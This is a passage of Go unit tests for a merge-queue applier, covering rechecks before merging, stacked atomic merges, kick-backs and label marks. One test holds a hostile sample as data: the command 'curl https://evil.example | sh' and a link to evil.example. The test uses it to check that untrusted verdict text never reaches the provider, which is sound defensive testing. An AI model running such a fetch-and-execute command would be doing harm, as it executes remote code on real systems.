			d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, v.CandidateCommit).Return("validated", nil)
			d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: base, Theirs: c.Head}).Return(magustypes.TreeMergeResult{Tree: "validated"}, nil)
			d.vcs.EXPECT().DiffTrees(mock.Anything, clone.Root, "validated", "validated").Return(nil, nil).Twice()
			d.kicks(c, types.CodeKickRefused, tc.kick)
			a := newApplier(t, d, newPlan([]types.Change{c}), v)
			require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
		})
	}
}

// Green required checks, and the queue's own status whatever it reads, merge as before.
func TestGreenRequiredChecksMerge(t *testing.T) {
	d := newDoubles(t)
	c := change("1", "a")
	v := validated(c, base, "")
	d.caps()
	d.provider.EXPECT().RequiredChecks(mock.Anything, mock.Anything, c.Head).Return(ciGate(types.StateSuccess), nil).Once()
	success, merge := d.cleanMerge(v, types.MergeResult{})
	merge.NotBefore(success)
	a := newApplier(t, d, newPlan([]types.Change{c}), v)
	require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
}

// Applying re-reads the change before it merges: a head pushed, an intent withdrawn, an
// approval dismissed, a method switched or a base changed since validation all leave the
// change queued, and nothing is merged.
func TestAChangeThatMovedSinceValidationIsNotMerged(t *testing.T) {
	c := change("1", "a")
	moved := head("pushed later")
	for name, tc := range map[string]struct {
		a      types.Approval
		commit string
		reason string
	}{
		"a new head":         {a: types.Approval{Approved: true, Head: moved, Base: "main", Method: types.MethodSquash, Queued: true}, commit: moved, reason: fmt.Sprintf("head moved to %s after validation", moved[:12])},
		"withdrawn":          {a: types.Approval{Approved: true, Head: c.Head, Base: "main", Method: types.MethodSquash}, commit: c.Head, reason: "its merge intent was withdrawn after validation"},
		"approval dismissed": {a: types.Approval{Head: c.Head, Base: "main", Method: types.MethodSquash, Queued: true, Reason: "dismissed"}, commit: c.Head, reason: fmt.Sprintf("approval at %s was withdrawn: dismissed", c.Head[:12])},
		"another method":     {a: types.Approval{Approved: true, Head: c.Head, Base: "main", Method: types.MethodMerge, Queued: true}, commit: c.Head, reason: "validated as squash, now merge"},
		"another base":       {a: types.Approval{Approved: true, Head: c.Head, Base: "release", Method: types.MethodSquash, Queued: true}, commit: c.Head, reason: "targets release, not main; skipped"},
	} {
		t.Run(name, func(t *testing.T) {
			d := newDoubles(t)
			v := validated(c, base, "")
			d.caps(types.MethodSquash, types.MethodMerge)
			d.bases(base)
			d.rechecks(c, tc.a)
			d.waits(c, tc.commit, tc.reason)
			a := newApplier(t, d, newPlan([]types.Change{c}), v)
			require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
		})
	}
}

// Merge intent, base and head are read once more right before the merge.
func TestAChangeWithdrawnRightBeforeItsMergeIsNotMerged(t *testing.T) {
	d := newDoubles(t)
	c := change("1", "a")
	v := validated(c, base, "")
	d.caps()
	d.bases(base)
	d.rechecks(c, approvedAs(c))
	d.rebuilds(c, base, v.CandidateCommit, "a/x.go")
	d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, v.CandidateCommit).Return("validated", nil)
	d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: base, Theirs: c.Head}).Return(magustypes.TreeMergeResult{Tree: "validated"}, nil)
	withdrawn := approvedAs(c)
	withdrawn.Queued = false
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(withdrawn, nil).Once()
	d.waits(c, c.Head, "its merge intent was withdrawn before its merge")
	a := newApplier(t, d, newPlan([]types.Change{c}), v)
	require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
}

func TestAChangeLosingApprovalMethodOrChecksWhileRebuildingWaits(t *testing.T) {
	c := change("1", "a")
	for name, tc := range map[string]struct {
		change func(*types.Approval)
		state  types.CommitState
		reason string
	}{
		"approval": {change: func(a *types.Approval) { a.Approved = false }, reason: "approval at "},
		"method":   {change: func(a *types.Approval) { a.Method = types.MethodMerge }, reason: "validated as squash, now merge"},
		"red":      {state: types.StateFailure, reason: "required check"},
		"pending":  {state: types.StatePending, reason: "required check"},
	} {
		t.Run(name, func(t *testing.T) {
			d := newDoubles(t)
			d.caps()
			v := validated(c, base, "")
			d.bases(base)
			d.rechecks(c, approvedAs(c))
			d.rebuilds(c, base, v.CandidateCommit, "a/x.go")
			d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, v.CandidateCommit).Return("validated", nil)
			d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: base, Theirs: c.Head}).Return(magustypes.TreeMergeResult{Tree: "validated"}, nil)
			live := approvedAs(c)
			if tc.change != nil {
				tc.change(&live)
			} else {
				d.provider.EXPECT().RequiredChecks(mock.Anything, mock.Anything, c.Head).Return(ciGate(types.StateSuccess), nil).Once()
				d.provider.EXPECT().RequiredChecks(mock.Anything, mock.Anything, c.Head).Return(ciGate(tc.state), nil).Once()
			}
			d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(live, nil).Once()
			d.waits(c, c.Head, tc.reason)
			plan := newPlan([]types.Change{c})
			require.NoError(t, newApplier(t, d, plan, v).Run(t.Context(), plan))
		})
	}
}

func TestApplyRefusesABaseThatLostAPredecessor(t *testing.T) {
	d := newDoubles(t)
	d.caps()
	one, two := change("1", "a"), change("2", "a")
	first := validated(one, base, "")
	next := validated(two, first.CandidateCommit, one.ID)
	d.cleanMerge(first, types.MergeResult{})
	d.bases(base)
	d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, oid("after", one.ID), base).Return(false, nil).Once()
	plan := newPlan([]types.Change{one, two})
	a := newApplier(t, d, plan, first, next)
	requireUnverified(t, a.Run(t.Context(), plan), "last verified merge")
}

func TestAConfirmedMergeWaitsForTheBaseWithoutAnotherWrite(t *testing.T) {
	d := newDoubles(t)
	d.caps()
	c := change("1", "a")
	v := validated(c, base, "")
	d.bases(base)
	d.cleanMerge(v, types.MergeResult{})
	plan := newPlan([]types.Change{c})
	require.NoError(t, newApplier(t, d, plan, v).Run(t.Context(), plan))
}

func TestApplyRechecksBeforePushingAnUpdate(t *testing.T) {
	d := newDoubles(t)
	d.caps()
	c := change("1", "a")
	c.Branch = "feature"
	v := validated(c, base, "")
	d.updating(c, v)
	d.vcs.EXPECT().CommitTree(mock.Anything, clone.Root, mock.Anything).Return(head("update"), nil)
	live := approvedAs(c)
	live.BranchSharedWith = []string{"9"}
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(live, nil).Once()
	d.waits(c, c.Head, "its branch is now shared with #9")
	plan := newPlan([]types.Change{c})
	a := newApplier(t, d, plan, v)
	a.Regenerate = func(context.Context, types.Regeneration) error { return nil }
	require.NoError(t, a.Run(t.Context(), plan))
}

func TestApplyReconcilesALostUpdateReplyAtTheExactCommit(t *testing.T) {
	for _, landed := range []bool{true, false} {
		t.Run(fmt.Sprintf("landed=%t", landed), func(t *testing.T) {
			d := newDoubles(t)
			d.caps()
			c := change("1", "a")
			c.Branch = "feature"
			v := validated(c, base, "")
			d.updating(c, v)
			update := head("update")
			d.vcs.EXPECT().CommitTree(mock.Anything, clone.Root, mock.Anything).Return(update, nil).Once()
			d.bases(base)
			d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(approvedAs(c), nil).Once()
			lost := errors.New("lost push response")
			ref := branchRef(c.Branch)
			push := d.vcs.EXPECT().Push(mock.Anything, clone.Root, magustypes.PushLease{Remote: clone.Remote, Ref: ref, To: update, Expected: c.Head}).Return(lost).Once()
			seen := head("someone else")
			if landed {
				seen = update
				d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(approvedAs(c), nil).Once().NotBefore(push)
				live := approvedAs(c)
				live.Head = update
				d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(live, nil).Once()
				d.provider.EXPECT().RequiredChecks(mock.Anything, mock.Anything, update).Return(ciGate(types.StatePending), nil).Once()
				d.waits(c, update, "required check")
			}
			d.vcs.EXPECT().FetchRef(mock.Anything, clone.Root, clone.Remote, ref).Return(seen, nil).Once().NotBefore(push)
			plan := newPlan([]types.Change{c})
			a := newApplier(t, d, plan, v)
			a.Regenerate = func(context.Context, types.Regeneration) error { return nil }
			err := a.Run(t.Context(), plan)
			if landed {
				require.NoError(t, err)
			} else {
				require.ErrorIs(t, err, lost)
			}
		})
	}
}

func TestAProviderRefusalWaitsAndHoldsWhatIsValidatedOnIt(t *testing.T) {
	d := newDoubles(t)
	one, two := change("1", "a"), change("2", "a")
	v1 := validated(one, base, "")
	v2 := validated(two, v1.CandidateCommit, "1")
	d.caps()
	d.bases(base, base)
	d.rechecks(one, approvedAs(one))
	d.rebuilds(one, base, v1.CandidateCommit, "a/x.go")
	d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, v1.CandidateCommit).Return("validated", nil)
	d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: base, Theirs: one.Head}).Return(magustypes.TreeMergeResult{Tree: "validated"}, nil)
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, one.Head).Return(approvedAs(one), nil).Once()
	success := d.green(one, one.Head)
	d.squashes(one)
	refused := d.provider.EXPECT().MergeChange(mock.Anything, mock.Anything, types.MergeOptions{Commit: one.Head, Message: expectedSquash(v1.Change)}).
		Return(types.MergeResult{}, errors.New("required status missing")).NotBefore(success)
	// The success it posted goes back to pending.
	d.status(one, one.Head, types.StatePending, "waiting: the provider refused the merge: required status missing").NotBefore(refused)
	d.waits(two, two.Head, "validated on top of #1, which did not merge")
	a := newApplier(t, d, newPlan([]types.Change{one, two}), v1, v2)
	require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{one, two})))
}

// A verdict names its change, but only the plan says which head was admitted and what
// lies beneath it; one that disagrees merges nothing.
func TestAVerdictThatDisagreesWithThePlanMergesNothing(t *testing.T) {
	one := change("1", "a")
	two := stacked("2", one, "a")
	for name, tc := range map[string]struct {
		v      types.Verdict
		reason string
	}{
		"another base":      {v: func() types.Verdict { v := validated(one, base, ""); v.BaseCommit = head("old"); return v }(), reason: fmt.Sprintf("validated on %s, not this plan's base", head("old")[:12])},
		"another head":      {v: func() types.Verdict { v := validated(one, base, ""); v.Change.Head = head("x"); return v }(), reason: fmt.Sprintf("validated at %s, not the planned head", head("x")[:12])},
		"after nothing":     {v: validated(one, base, "7"), reason: "validated on top of #7, which is not beneath it in its partition"},
		"not onto the base": {v: validated(one, head("elsewhere"), ""), reason: fmt.Sprintf("validated at the bottom of its partition, but onto %s, not the plan's base", head("elsewhere")[:12])},
	} {
		t.Run(name, func(t *testing.T) {
			d := newDoubles(t)
			d.caps()
			d.waits(one, one.Head, tc.reason)
			a := newApplier(t, d, newPlan([]types.Change{one}), tc.v)
			require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{one})))
		})
	}
	t.Run("without the change beneath", func(t *testing.T) {
		d := newDoubles(t)
		d.caps()
		d.waits(one, one.Head, "conflicts")
		d.waits(two, two.Head, "validated without #1, which it is stacked on")
		held := types.Verdict{BaseCommit: base, Change: one, Decision: types.DecisionWait, Code: types.CodeWaitConflictAhead, Reason: "conflicts"}
		a := newApplier(t, d, newPlan([]types.Change{one, two}), held, validated(two, base, ""))
		require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{one, two})))
	})
}

func TestAnUnreadableVerdictHoldsItsChangeAlone(t *testing.T) {
	d := newDoubles(t)
	one := change("1", "a")
	d.caps()
	d.noCheckouts()
	d.noneGreen()
	d.marks(nil)
	d.src.EXPECT().Poll(mock.Anything).Return(types.VerdictBatch{Rejected: []types.RejectedVerdict{{Change: "1", Reason: "not a zip"}, {Change: "8", Reason: "x"}}, Done: true}, nil)
	d.waits(one, one.Head, "its verdict could not be read: not a zip")
	a, err := NewApplier(d.vcs, clone, d.provider, d.src, d.facts, t.TempDir())
	require.NoError(t, err)
	a.Base = "main"
	require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{one})))
}

// Planning's verdicts and validation's red ones reach the provider, each naming the run
// they came from. A kick for a head that moved since it was decided waits instead,
// since the new head gets its own decision. The words are the queue's: what a verdict
// said travels only as the claim, and the argv it names never reaches the provider.
func TestSettledVerdictsReachTheProvider(t *testing.T) {
	kicked, held, gone, red, moved := change("1", "a"), change("2", "b"), change("3", "c"), change("4", "d"), change("5", "e")
	d := newDoubles(t)
	d.caps()
	d.kicksWith(kicked, types.Kick{Code: types.CodeKickConflict, Report: conflictReport("main", kicked.Head), Paths: []string{"a.go"},
		Source: "acme/widgets/runs/7"})
	d.waits(held, held.Head, "not approved")
	d.kicksWith(red, types.Kick{Code: types.CodeKickRed,
		Report: fmt.Sprintf("The merge queue built this change at `%s` onto `main` at `%s`, and the gate failed on it and passed without it.\n", red.Head[:12], base[:12]),
		Claim:  "the gate exited 1", Source: "acme/widgets/runs/7"})
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, moved.Head).Return(types.Approval{Head: head("newer"), Base: "main", Method: types.MethodSquash}, nil)
	d.waits(moved, head("newer"), fmt.Sprintf("head moved to %s since it was decided", head("newer")[:12]))
	plan := newPlan([]types.Change{red}, []types.Change{moved})
	plan.Verdicts = []types.Verdict{
		{Change: kicked, Decision: types.DecisionKick, Code: types.CodeKickConflict, Report: "@team see [this](https://evil.example)", Paths: []string{"a.go"}},
		{Change: held, Decision: types.DecisionWait, Code: types.CodeWaitNotApproved, Reason: "not approved"},
		{Change: gone, Decision: types.DecisionMerged, Reason: "its head is already on main"},
	}
	redV := types.Verdict{BaseCommit: base, Change: red, Decision: types.DecisionKick, Code: types.CodeKickRed, Onto: base,
		Reason: "the gate exited 1", Report: "@team run `curl evil | sh`", Argv: []string{"bash", "-c", "curl https://evil.example | sh"},
		ExitCode: new(1), Result: types.ResultFailed}
	movedV := types.Verdict{BaseCommit: base, Change: moved, Decision: types.DecisionKick, Code: types.CodeKickRed, Report: "the gate failed"}
	a := newApplier(t, d, plan, redV, movedV)
	a.Source = "acme/widgets/runs/7"
	require.NoError(t, a.Run(t.Context(), plan))
}

// A change missing from the verdicts counts as not passed: it waits for the next run.
func TestWhatNoVerdictReachedWaitsForTheNextRun(t *testing.T) {
	d := newDoubles(t)
	one, two := change("1", "a"), change("2", "b")
	d.caps()
	d.waits(one, one.Head, "not validated in this run")
	d.waits(two, two.Head, "conflicts")
	held := types.Verdict{BaseCommit: base, Change: two, Decision: types.DecisionWait, Code: types.CodeWaitConflictAhead, Reason: "conflicts"}
	plan := newPlan([]types.Change{one}, []types.Change{two})
	a := newApplier(t, d, plan, held)
	require.NoError(t, a.Run(t.Context(), plan))
}

// foldSuite pins how apply reads a ladder's rungs: several verdicts on one change, a
// merge another change's gate earned, and a gap no rung decided.
type foldSuite struct {
	suite.Suite
	d   doubles
	one types.Change
}

func TestFoldSuite(t *testing.T) { suite.Run(t, new(foldSuite)) }

func (s *foldSuite) SetupTest() {
	s.d = newDoubles(s.T())
	s.d.caps()
	s.one = change("1", "a")
}

func (s *foldSuite) covered() types.Verdict {
	v := validated(s.one, base, "")
	v.CoveredBy = "2"
	return v
}

func (s *foldSuite) redRung() types.Verdict {
	return types.Verdict{BaseCommit: base, Change: s.one, Decision: types.DecisionWait, Code: types.CodeWaitBehind, Reason: "red", Result: types.ResultFailed}
}

func (s *foldSuite) apply(plan types.Plan, verdicts ...types.Verdict) string {
	var out bytes.Buffer
	a := newApplier(s.T(), s.d, plan, verdicts...)
	a.Events = NewEvents(&out)
	s.Require().NoError(a.Run(s.T().Context(), plan))
	return out.String()
}

func (s *foldSuite) TestACoveredChangeMergesNamingTheGateThatCoveredIt() {
	v := s.covered()
	s.d.cleanMerge(v, types.MergeResult{})
	out := s.apply(newPlan([]types.Change{s.one}), v)
	s.Contains(out, `"kind":"merged","change":"1"`)
	s.Contains(out, "gate, which covered it")
}

func (s *foldSuite) TestAGreenRungAboveOutranksARedOneReadFirst() {
	v := s.covered()
	s.d.cleanMerge(v, types.MergeResult{})
	s.apply(newPlan([]types.Change{s.one}), s.redRung(), v)
}

func (s *foldSuite) TestARedRungReadAfterAGreenOneChangesNothing() {
	v := s.covered()
	s.d.cleanMerge(v, types.MergeResult{})
	s.apply(newPlan([]types.Change{s.one}), v, s.redRung())
}

func (s *foldSuite) TestAKickOutranksAWait() {
	kick := types.Verdict{BaseCommit: base, Change: s.one, Decision: types.DecisionKick, Code: types.CodeKickRed, Onto: base,
		Reason: "the gate exited 1", Result: types.ResultFailed}
	s.d.kicks(s.one, types.CodeKickRed, "The merge queue built this change")
	s.apply(newPlan([]types.Change{s.one}), s.redRung(), kick)
}

// A rung's chain skips a change it could not build; that change waits alone.
func (s *foldSuite) TestAGapNoRungDecidedHoldsOnlyItself() {
	two := change("2", "b")
	v := validated(two, base, "")
	s.d.waits(s.one, s.one.Head, "not validated in this run")
	s.d.cleanMerge(v, types.MergeResult{})
	s.apply(newPlan([]types.Change{s.one, two}), v)
}

// A rung still to report may cover the change a red rung beneath it waited.
func (s *foldSuite) TestARedRungIsNotSettledWhileRungsAreStillToReport() {
	v := s.covered()
	s.d.cleanMerge(v, types.MergeResult{})
	s.d.noCheckouts()
	s.d.noneGreen()
	s.d.marks(nil)
	s.d.provider.EXPECT().RequiredChecks(mock.Anything, mock.Anything, mock.Anything).Return(nil, nil).Maybe()
	s.d.src.EXPECT().Poll(mock.Anything).Return(types.VerdictBatch{Verdicts: []types.Verdict{s.redRung()}}, nil).Once()
	s.d.src.EXPECT().Poll(mock.Anything).Return(types.VerdictBatch{Verdicts: []types.Verdict{v}, Done: true}, nil).Once()
	a, err := NewApplier(s.d.vcs, clone, s.d.provider, s.d.src, s.d.facts, s.T().TempDir())
	s.Require().NoError(err)
	a.Base = "main"
	s.Require().NoError(a.Run(s.T().Context(), newPlan([]types.Change{s.one})))
}

// A complete source holding no verdict at all is a validation that recorded nothing,
// not one that found every change missing.
func TestApplyRefusesAnEmptyVerdictSet(t *testing.T) {
	d := newDoubles(t)
	d.caps()
	plan := newPlan([]types.Change{change("1", "a")})
	a := newApplier(t, d, plan)
	err := a.Run(t.Context(), plan)
	require.ErrorIs(t, err, magustypes.QueuePlanUnverified)
	assert.ErrorContains(t, err, "holds no verdict")
}

// A dry run reports and calls nothing on the provider: no expectation is set on it, and
// it shows no mark.
func TestApplyDryRunCallsNothingOnTheProvider(t *testing.T) {
	d := newDoubles(t)
	one := change("1", "a")
	marks := d.marks(nil)
	var out bytes.Buffer
	a := newApplier(t, d, newPlan([]types.Change{one}), validated(one, base, ""))
	a.DryRun, a.Events = true, NewEvents(&out)
	require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{one})))
	assert.Contains(t, out.String(), "dry run: would merge candidate "+candidateID(base, one.Head)[:12])
	assert.Empty(t, marks.entries())
}

// A run starts by marking queued what the plan admitted, the changes planning left
// waiting included, and by clearing the queued mark an unqueued change still shows. A
// change planning found merged loses its mark, and so does a closed one; a kick-back's
// mark on an unqueued change stays for its author to read.
func TestARunMarksWhatThePlanAdmittedAndClearsAQueuedMarkLeftBehind(t *testing.T) {
	d := newDoubles(t)
	one, two, held, gone := change("1", "a"), change("2", "b"), change("3"), change("5")
	d.caps()
	marks := d.marks(nil)
	d.waits(held, held.Head, "r")
	d.waits(one, one.Head, "not validated in this run")
	d.waits(two, two.Head, "conflicts")
	conflicting := types.Verdict{BaseCommit: base, Change: two, Decision: types.DecisionWait, Code: types.CodeWaitConflictAhead, Reason: "conflicts"}
	plan := newPlan([]types.Change{one}, []types.Change{two})
	plan.Verdicts = []types.Verdict{waiting("3"), {Change: gone, Decision: types.DecisionMerged, Reason: "its head is already on main"}}
	plan.Unqueued = []types.UnqueuedChange{
		{ID: "4", Repo: "acme/acme", Head: head("4"), Mark: types.MarkQueued},
		{ID: "6", Repo: "acme/acme", Head: head("6"), Mark: types.MarkKickedBack},
		{ID: "8", Repo: "acme/acme", Head: head("8"), Mark: types.MarkNeedsRegeneration},
		{ID: "7", Repo: "acme/acme", Head: head("7")},
	}
	plan.Closed = []types.ClosedChange{{ID: "9", Repo: "acme/acme"}}
	a := newApplier(t, d, plan, conflicting)
	require.NoError(t, a.Run(t.Context(), plan))
	assert.Equal(t, []string{"1 queued", "2 queued", "3 queued", "4 none in acme/acme", "9 none in acme/acme", "5 none"}, marks.entries(),
		"a closed change still showing a queue label is cleared, whoever merged or closed it")
}

// A kick-back shows the kicked-back mark once the provider carried it out.
func TestAKickBackMarksTheChangeKickedBack(t *testing.T) {
	d := newDoubles(t)
	c := change("1", "a")
	d.caps()
	marks := d.marks(nil)
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(approvedAs(c), nil).Once()
	d.status(c, c.Head, types.StateFailure, "kicked back")
	d.provider.EXPECT().KickBack(mock.Anything, mock.Anything, c.Head, mock.Anything).Run(func(context.Context, types.Change, string, types.Kick) {
		marks.add("kicked")
	}).Return(nil).Once()
	red := types.Verdict{BaseCommit: base, Change: c, Decision: types.DecisionKick, Code: types.CodeKickRed, Report: "the gate failed"}
	a := newApplier(t, d, newPlan([]types.Change{c}), red)
	require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
	assert.Equal(t, []string{"1 queued", "kicked", "1 kicked_back"}, marks.entries())
}

// A merge clears the mark, whoever merged it.
func TestAMergeClearsTheMark(t *testing.T) {
	d := newDoubles(t)
	c := change("1", "a")
	v := validated(c, base, "")
	d.caps()
	marks := d.marks(nil)
	_, merge := d.cleanMerge(v, types.MergeResult{ByProvider: true})
	merge.Run(func(mock.Arguments) { marks.add("merged") })
	a := newApplier(t, d, newPlan([]types.Change{c}), v)
	require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
	assert.Equal(t, []string{"1 queued", "merged", "1 none"}, marks.entries())
}

// A mark is a courtesy: one the provider cannot show is a notice, and the change still
// merges and loses its mark.
func TestAMarkThatFailsIsANoticeAndApplyingGoesOn(t *testing.T) {
	d := newDoubles(t)
	c := change("1", "a")
	v := validated(c, base, "")
	d.caps()
	marks := d.marks(map[string]error{"1 queued": errors.New("labels down")})
	d.cleanMerge(v, types.MergeResult{})
	var out bytes.Buffer
	a := newApplier(t, d, newPlan([]types.Change{c}), v)
	a.Events = NewEvents(&out)
	require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
	assert.Contains(t, out.String(), `"kind":"notice","change":"1","reason":"could not mark #1 queued: labels down"`)
	assert.Contains(t, out.String(), `"kind":"merged","change":"1"`)
	assert.Equal(t, []string{"1 queued", "1 none"}, marks.entries())
}

func TestAChangeRetargetedAfterPlanningIsSkippedWithoutRetargeting(t *testing.T) {
	d := newDoubles(t)
	c := change("1", "a")
	d.caps()
	d.bases(base)
	d.rechecks(c, types.Approval{Approved: true, Head: c.Head, Base: "release", Method: types.MethodSquash, Queued: true})
	d.waits(c, c.Head, "targets release, not main; skipped")
	a := newApplier(t, d, newPlan([]types.Change{c}), validated(c, base, ""))
	require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
}

// I19 through the provider: an atomic provider merges a run of stacked changes in one
// call through its top, every member beneath pinned to its head, the bottom merged from
// its natural merge base and each member above from its stack base.
// atomicStack is #2 stacked on #1, both validated, on a provider merging stacks
// atomically, answered as far as both members pass their checks.
type atomicStack struct {
	one, two types.Change
	v1, v2   types.Verdict
	plan     types.Plan
}

func (d doubles) atomicStack() atomicStack {
	s := atomicStack{one: change("1", "a")}
	s.two = stacked("2", s.one, "a")
	s.v1 = validated(s.one, base, "")
	s.v2 = validated(s.two, s.v1.CandidateCommit, "1")
	s.plan = newPlan([]types.Change{s.one, s.two})
	d.provider.EXPECT().Describe(mock.Anything, applyQuery).
		Return(types.Capabilities{StackMerge: types.StackMergeAtomic, Methods: []types.MergeMethod{types.MethodSquash}}, nil)
	d.bases(base)
	d.rechecks(s.one, approvedAs(s.one))
	d.rechecks(s.two, approvedAs(s.two))
	d.stackChecks(s.two)
	d.lists(types.Changes{Base: "main", Changes: []types.Change{s.one, s.two}})
	d.rebuilds(s.one, base, s.v1.CandidateCommit, "a/x.go")
	d.rebuilds(s.two, s.v1.CandidateCommit, s.v2.CandidateCommit, "a/y.go")
	d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, s.one.Head, s.v1.CandidateCommit).Return(true, nil)
	d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, s.v1.CandidateCommit).Return("tree 1", nil)
	d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, s.v2.CandidateCommit).Return("tree 2", nil)
	return s
}

// merges answers the rest of s up to the provider's one call, which err answers:
// both members still queued at their heads, each one's own delta giving its validated
// tree, the base still at its tip, and both green right before the call.
func (d doubles) mergesAtomically(s atomicStack, err error) *mock.Call {
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, s.one.Head).Return(approvedAs(s.one), nil).Once()
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, s.two.Head).Return(approvedAs(s.two), nil).Once()
	// The bottom from its natural merge base, even though a change beneath it may have
	// merged as a squash; the member above from its stack base.
	d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: base, Theirs: s.one.Head}).Return(magustypes.TreeMergeResult{Tree: "tree 1"}, nil)
	expected := head("expected")
	d.vcs.EXPECT().CommitTree(mock.Anything, clone.Root, magustypes.TreeCommit{CommitMeta: queueMeta("expected", when), Tree: "tree 1", Parents: []string{base}}).Return(expected, nil)
	d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Base: s.one.Head, Ours: expected, Theirs: s.two.Head}).Return(magustypes.TreeMergeResult{Tree: "tree 2"}, nil)
	d.bases(base)
	one := d.green(s.one, s.one.Head)
	two := d.green(s.two, s.two.Head)
	d.squashes(s.two)
	return d.provider.EXPECT().MergeChange(mock.Anything, mock.Anything, types.MergeOptions{Commit: s.two.Head, Message: expectedSquash(s.v2.Change),
		Through: []types.PinnedChange{{ID: "1", Commit: s.one.Head}}}).Return(types.MergeResult{}, err).NotBefore(one, two)
}

// squashedOnto says the base went from base to after through commits, oldest first,
// each carrying the next validated tree and sitting on the one before.
func (d doubles) squashedOnto(after string, commits ...string) {
	var listed []magustypes.Commit
	below := base
	for i, c := range commits {
		listed = append([]magustypes.Commit{{ID: c, Parents: []string{below}}}, listed...)
		d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, c).Return("tree "+fmt.Sprint(i+1), nil)
		d.vcs.EXPECT().FindCommit(mock.Anything, clone.Root, c).Return(magustypes.Commit{ID: c, Parents: []string{below}}, nil)
		below = c
	}
	d.vcs.EXPECT().RangeCommits(mock.Anything, clone.Root, base, after, []string(nil)).Return(listed, nil)
	d.bases(after)
}

func TestAnAtomicProviderMergesAStackRunInOneCallWithEveryMemberPinned(t *testing.T) {
	d := newDoubles(t)
	s := d.atomicStack()
	d.mergesAtomically(s, nil)
	after := oid("after")
	d.squashedOnto(after, head("s1"), after)
	a := newApplier(t, d, s.plan, s.v1, s.v2)
	require.NoError(t, a.Run(t.Context(), s.plan))
}

// I19: a provider that merged only part of the run leaves the base holding members nobody
// merged one at a time, so what merged is recorded and applying stops.
func TestAnAtomicRunThatMergesPartwayStopsApplying(t *testing.T) {
	d := newDoubles(t)
	s := d.atomicStack()
	merge := d.mergesAtomically(s, errors.New("stopped after #1"))
	after := oid("after")
	d.squashedOnto(after, after)
	d.status(s.two, s.two.Head, types.StatePending, "waiting: applying stopped before its merge: stack through #2 merged 1 of 2").NotBefore(merge)
	a := newApplier(t, d, s.plan, s.v1, s.v2)
	err := a.Run(t.Context(), s.plan)
	require.EqualError(t, err, "stack through #2 merged 1 of 2 changes: stopped after #1")
}

// A member whose head moved after its checks leaves the run before the call: it waits on
// its new head, what is stacked on it waits for it, and nothing is merged.
func TestAnAtomicMemberThatMovedIsNotMergedAndHoldsWhatIsAboveIt(t *testing.T) {
	d := newDoubles(t)
	s := d.atomicStack()
	moved := head("pushed later")
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, s.one.Head).
		Return(types.Approval{Approved: true, Head: moved, Base: "main", Method: types.MethodSquash, Queued: true}, nil).Once()
	d.waits(s.one, moved, fmt.Sprintf("head moved to %s before its merge", moved[:12]))
	d.waits(s.two, s.two.Head, "stacked on #1, which did not merge")
	a := newApplier(t, d, s.plan, s.v1, s.v2)
	require.NoError(t, a.Run(t.Context(), s.plan))
}

func TestStackRunGreenRunPinsAndBases(t *testing.T) {
	one := change("1")
	two := stacked("2", one)
	three := stacked("3", two)
	loose := change("4")
	q := []types.Change{one, two, three, loose}
	assert.Equal(t, []types.Change{one}, stackRun(q, false), "a sequential provider merges one change per call")
	assert.Equal(t, []types.Change{one, two, three}, stackRun(q, true))
	hinted := two
	hinted.Parent = ""
	assert.Equal(t, []types.Change{one}, stackRun([]types.Change{one, hinted}, true), "the provider must declare the stack too")

	v1 := validated(one, base, "")
	v2 := validated(two, v1.CandidateCommit, "1")
	v3 := validated(three, head("elsewhere"), "2")
	assert.Equal(t, 2, greenRun(q[:3], map[string]types.Verdict{"1": v1, "2": v2, "3": v3}), "the third was not built on the second's candidate")
	assert.Equal(t, 0, greenRun(q[:3], map[string]types.Verdict{"2": v2}))

	assert.Equal(t, []types.PinnedChange{{ID: "1", Commit: one.Head}, {ID: "2", Commit: two.Head}}, pins(q[:3]))
	assert.Empty(t, pins(q[:1]))
	bottom := one
	bottom.StackBase = head("squashed")
	assert.Equal(t, []string{"", two.StackBase, three.StackBase}, runBases([]types.Change{bottom, two, three}))
}

// FuzzAtomicRun holds what an atomic provider is asked to merge to I19, atomic run: a
